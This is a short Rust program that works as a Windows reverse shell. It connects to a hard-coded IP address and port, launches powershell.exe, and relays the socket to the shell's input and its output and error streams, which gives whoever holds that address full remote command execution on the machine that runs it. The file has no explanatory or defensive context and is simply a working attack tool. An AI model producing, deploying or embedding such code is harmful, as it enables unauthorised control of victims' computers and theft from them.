use std::io::{self, Read, Write};
use std::net::TcpStream;
use std::process::{Command, Stdio};
use std::thread;

fn main() {
    let addr = "172.97.30.232:3991";
    
    if let Ok(mut stream) = TcpStream::connect(addr) {
        let mut child = Command::new("powershell.exe")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("Error");

        let mut stdin = child.stdin.take().expect("error stdin");
        let mut stdout = child.stdout.take().expect("error stdout");
        let mut stderr = child.stderr.take().expect("error stderr");

        let mut socket_reader = stream.try_clone().expect("Error clonar stream");
        let mut socket_writer = stream;

        thread::spawn(move || {
            let _ = io::copy(&mut socket_reader, &mut stdin);
        });

        let mut socket_out = socket_writer.try_clone().expect("Error clon");
        thread::spawn(move || {
            let _ = io::copy(&mut stdout, &mut socket_out);
        });

        thread::spawn(move || {
            let _ = io::copy(&mut stderr, &mut socket_writer);
        });

        let _ = child.wait();
    }
}